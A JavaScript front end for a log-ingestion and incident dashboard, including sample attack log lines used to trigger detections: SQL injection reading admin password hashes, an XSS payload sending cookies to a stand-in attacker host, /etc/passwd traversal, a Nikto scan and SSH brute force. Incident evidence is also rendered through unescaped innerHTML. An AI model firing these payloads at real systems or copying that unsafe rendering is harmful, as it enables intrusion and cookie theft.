document.addEventListener('DOMContentLoaded', () => {
    const ingestForm = document.getElementById('ingest-form');
    const ingestServer = document.getElementById('ingest-server');
    const ingestIp = document.getElementById('ingest-ip');
    const ingestUser = document.getElementById('ingest-user');
    const ingestType = document.getElementById('ingest-type');
    const ingestMsg = document.getElementById('ingest-msg');
    
    const incidentSearch = document.getElementById('incident-search');
    const tabButtons = document.querySelectorAll('.tab-btn');
    const incidentsFeed = document.getElementById('incidents-feed');
    const noIncidentsMsg = document.getElementById('no-incidents-msg');
    
    const resetLogsBtn = document.getElementById('reset-logs-btn');
    const templateButtons = document.querySelectorAll('.tmpl-btn');

    // Modal elements
    const threatModal = document.getElementById('threat-modal');
    const modalSeverity = document.getElementById('modal-severity');
    const modalTitle = document.getElementById('modal-title');
    const modalId = document.getElementById('modal-id');
    const modalServer = document.getElementById('modal-server');
    const modalIp = document.getElementById('modal-ip');
    const modalUser = document.getElementById('modal-user');
    const modalRule = document.getElementById('modal-rule');
    const modalTime = document.getElementById('modal-time');
    const modalEvidence = document.getElementById('modal-evidence');
    const modalDesc = document.getElementById('modal-desc');
    const modalMitigationCode = document.getElementById('modal-mitigation-code');
    const modalCloseBtn = document.getElementById('modal-close-btn');
    const modalBackdrop = threatModal.querySelector('.modal-backdrop');
    
    const cmdTabButtons = document.querySelectorAll('.cmd-tab-btn');

    let activeIncidents = [];
    let currentSeverityFilter = 'all';
    let selectedThreatMitigation = null; // Store active mitigation block

    // Define threat payload templates
    const threatTemplates = {
        sqli: {
            server: "mumbai-core-db-01",
            ip: "203.0.113.88",
            user: "anonymous",
            type: "HTTP_ACCESS",
            msg: "GET /api/v2/users?id=99%20UNION%20SELECT%20NULL,username,password_hash%20FROM%20admins-- HTTP/1.1 500 284 Mozilla/5.0"
        },
        xss: {
            server: "delhi-edge-nginx",
            ip: "198.51.100.99",
            user: "visitor",
            type: "HTTP_ACCESS",
            msg: "POST /api/v1/comments HTTP/1.1 400 98 comment=<script>window.location='http://attacker-india.in/steal?cookie='+document.cookie</script>"
        },
        traversal: {
            server: "bengaluru-gateway-prod",
            ip: "203.0.113.250",
            user: "anonymous",
            type: "HTTP_ACCESS",
            msg: "GET /static/../../../../etc/passwd HTTP/1.1 400 24 curl/7.68.0"
        },
        scanner: {
            server: "bengaluru-gateway-prod",
            ip: "115.110.12.89",
            user: "unknown",
            type: "HTTP_ACCESS",
            msg: "GET /wp-admin/index.php HTTP/1.1 404 95 Mozilla/5.0 (Nikto/2.1.6)"
        },
        bruteforce: {
            server: "kolkata-auth-server",
            ip: "103.45.12.22",
            user: "root",
            type: "SSH",
            msg: "Failed password for root from 103.45.12.22 port 49822 ssh2"
        }
    };

    // Load template click handlers
    templateButtons.forEach(btn => {
        btn.addEventListener('click', () => {
            const type = btn.dataset.type;
            const data = threatTemplates[type];
            if (data) {
                ingestServer.value = data.server;
                ingestIp.value = data.ip;
                ingestUser.value = data.user;
                ingestType.value = data.type;
                ingestMsg.value = data.msg;
            }
        });
    });

    // Ingest Log Submit handler
    ingestForm.addEventListener('submit', async (e) => {
        e.preventDefault();
        
        const payload = {
            server: ingestServer.value,
            source_ip: ingestIp.value,
            user: ingestUser.value || 'unknown',
            log_type: ingestType.value,
            message: ingestMsg.value
        };

        // If it's a brute force templates click, simulate 5 attempts instantly to trigger correlation
        if (ingestType.value === 'SSH' && ingestMsg.value.includes('Failed password') && ingestMsg.value === threatTemplates.bruteforce.msg) {
            for (let i = 0; i < 5; i++) {
                await fetch('/api/logs/ingest', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload)
                });
            }
            alert("Sent 5 failed SSH authentication logs. Correlation engine triggered.");
            ingestForm.reset();
            loadIncidents();
            return;
        }

        try {
            const res = await fetch('/api/logs/ingest', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify(payload)
            });

            const data = await res.json();
            if (res.ok) {
                if (data.alert_triggered) {
                    alert(`🚨 Aegis Alert: ${data.incident.type} detected from IP ${data.incident.source_ip}!`);
                }
                ingestForm.reset();
                loadIncidents();
            } else {
                alert(`Ingestion Error: ${data.error}`);
            }
        } catch(err) {
            alert(`Network Error: ${err.message}`);
        }
    });

    // Reset logs feed
    resetLogsBtn.addEventListener('click', async () => {
        if (confirm("Reset current logs to seed database?")) {
            await fetch('/api/logs/reset', { method: 'POST' });
            loadIncidents();
        }
    });

    // Fetch and populate incidents
    async function loadIncidents() {
        try {
            const res = await fetch('/api/incidents');
            const data = await res.json();
            activeIncidents = data.incidents;
            
            // Render statistics metrics
            document.getElementById('metric-critical').textContent = data.stats.Critical;
            document.getElementById('metric-high').textContent = data.stats.High;
            document.getElementById('metric-medium').textContent = data.stats.Medium;
            document.getElementById('metric-total').textContent = data.stats.Total;
            
            // Highlight nodes on SVG map based on active alerts
            highlightNetworkNodes(activeIncidents);

            // Populate incidents listing
            filterAndRenderIncidents();

        } catch (e) {
            console.error("Failed to load active security logs.", e);
        }
    }

    // Map visual animation node states
    function highlightNetworkNodes(incidents) {
        // Reset nodes states
        const nodes = {
            delhi: { el: document.getElementById('node-delhi'), color: '#00d2fc', speed: '2s', count: 0 },
            mumbai: { el: document.getElementById('node-mumbai'), color: '#ff2a5f', speed: '2s', count: 0 },
            kolkata: { el: document.getElementById('node-kolkata'), color: '#ffd12a', speed: '2s', count: 0 },
            bengaluru: { el: document.getElementById('node-bengaluru'), color: '#00d2fc', speed: '2s', count: 0 }
        };

        // Determine server groupings and flag statuses
        incidents.forEach(inc => {
            const s = inc.server.toLowerCase();
            let targetNode = null;
            if (s.includes('delhi')) targetNode = nodes.delhi;
            else if (s.includes('mumbai')) targetNode = nodes.mumbai;
            else if (s.includes('kolkata')) targetNode = nodes.kolkata;
            else if (s.includes('bengaluru')) targetNode = nodes.bengaluru;

            if (targetNode) {
                targetNode.count++;
                if (inc.severity === 'Critical') {
                    targetNode.color = '#ff2a5f';
                    targetNode.speed = '0.5s'; // rapid warning pulse
                } else if (inc.severity === 'High' && targetNode.color !== '#ff2a5f') {
                    targetNode.color = '#ff9f43';
                    targetNode.speed = '1s';
                }
            }
        });

        // Apply attributes to SVG Elements
        Object.values(nodes).forEach(n => {
            if (!n.el) return;
            const ringNode = n.el.querySelector('circle:first-child');
            const pulseNode = n.el.querySelector('.node-ping');
            
            if (n.count > 0) {
                ringNode.setAttribute('stroke', n.color);
                pulseNode.setAttribute('stroke', n.color);
                pulseNode.style.animationDuration = n.speed;
                // Add a small pulse animation to ring
                ringNode.style.filter = `drop-shadow(0 0 5px ${n.color})`;
            } else {
                // Restore defaults
                const defaultColor = n.el.id === 'node-kolkata' ? '#ffd12a' : '#00d2fc';
                ringNode.setAttribute('stroke', defaultColor);
                pulseNode.setAttribute('stroke', defaultColor);
                pulseNode.style.animationDuration = '2s';
                ringNode.style.filter = 'none';
            }
        });
    }

    // Filter controls
    tabButtons.forEach(btn => {
        btn.addEventListener('click', () => {
            tabButtons.forEach(b => b.classList.remove('active'));
            btn.classList.add('active');
            currentSeverityFilter = btn.dataset.severity;
            filterAndRenderIncidents();
        });
    });

    incidentSearch.addEventListener('input', () => {
        filterAndRenderIncidents();
    });

    // Render list of incident cards
    function filterAndRenderIncidents() {
        const query = incidentSearch.value.toLowerCase().trim();
        incidentsFeed.innerHTML = '';
        
        const filtered = activeIncidents.filter(inc => {
            // Severity filter
            if (currentSeverityFilter !== 'all' && inc.severity !== currentSeverityFilter) {
                return false;
            }
            
            // Search text queries
            if (query) {
                const inId = inc.id.toLowerCase().includes(query);
                const inIp = inc.source_ip.toLowerCase().includes(query);
                const inType = inc.type.toLowerCase().includes(query);
                const inServer = inc.server.toLowerCase().includes(query);
                const inUser = inc.user.toLowerCase().includes(query);
                return inId || inIp || inType || inServer || inUser;
            }
            
            return true;
        });

        if (filtered.length === 0) {
            incidentsFeed.style.display = 'none';
            noIncidentsMsg.style.display = 'block';
        } else {
            incidentsFeed.style.display = 'flex';
            noIncidentsMsg.style.display = 'none';

            filtered.forEach(inc => {
                const card = document.createElement('div');
                card.className = `incident-item ${inc.severity.toLowerCase()}`;
                
                const timeFormatted = new Date(inc.timestamp).toLocaleTimeString();
                
                card.innerHTML = `
                    <div class="inc-header">
                        <div class="inc-meta-left">
                            <span class="badge ${inc.severity.toLowerCase()}">${inc.severity}</span>
                            <span class="inc-id">${inc.id}</span>
                        </div>
                        <span class="inc-time">${timeFormatted}</span>
                    </div>
                    <h3 class="inc-title">${inc.type}</h3>
                    <div class="inc-detail-row">
                        <span>Node: <strong>${inc.server}</strong></span>
                        <span>Source IP: <strong>${inc.source_ip}</strong></span>
                        <span>User: <strong>${inc.user}</strong></span>
                    </div>
                    <span class="inc-msg-snippet">${inc.evidence}</span>
                `;

                // Handle click action to open Details Modal
                card.addEventListener('click', () => {
                    openThreatModal(inc);
                });

                incidentsFeed.appendChild(card);
            });
        }
    }

    // Modal Control Functions
    function openThreatModal(incident) {
        modalSeverity.className = `severity-badge ${incident.severity.toLowerCase()}`;
        modalSeverity.textContent = incident.severity;
        modalTitle.textContent = incident.type;
        modalId.textContent = incident.id;
        modalServer.textContent = incident.server;
        modalIp.textContent = incident.source_ip;
        modalUser.textContent = incident.user;
        modalRule.textContent = `${incident.rule_id} Rules Engine`;
        modalTime.textContent = new Date(incident.timestamp).toLocaleString();
        
        modalEvidence.textContent = incident.evidence;
        modalDesc.textContent = incident.description;
        
        // Save current incident mitigation rule blocks
        selectedThreatMitigation = incident.mitigation;
        
        // Default platform is UFW
        cmdTabButtons.forEach(btn => btn.classList.remove('active'));
        document.querySelector('.cmd-tab-btn[data-platform="ufw"]').classList.add('active');
        modalMitigationCode.textContent = incident.mitigation.ufw;

        threatModal.style.display = 'flex';
    }

    // Handle Mitigation script platform tab toggling
    cmdTabButtons.forEach(btn => {
        btn.addEventListener('click', () => {
            cmdTabButtons.forEach(b => b.classList.remove('active'));
            btn.classList.add('active');
            
            const platform = btn.dataset.platform;
            if (selectedThreatMitigation && selectedThreatMitigation[platform]) {
                modalMitigationCode.textContent = selectedThreatMitigation[platform];
            }
        });
    });

    function closeThreatModal() {
        threatModal.style.display = 'none';
    }

    modalCloseBtn.addEventListener('click', closeThreatModal);
    modalBackdrop.addEventListener('click', closeThreatModal);

    // Initial log feed load
    loadIncidents();
    // Auto-refresh the log incident list every 10 seconds for real live updates
    setInterval(loadIncidents, 10000);
});
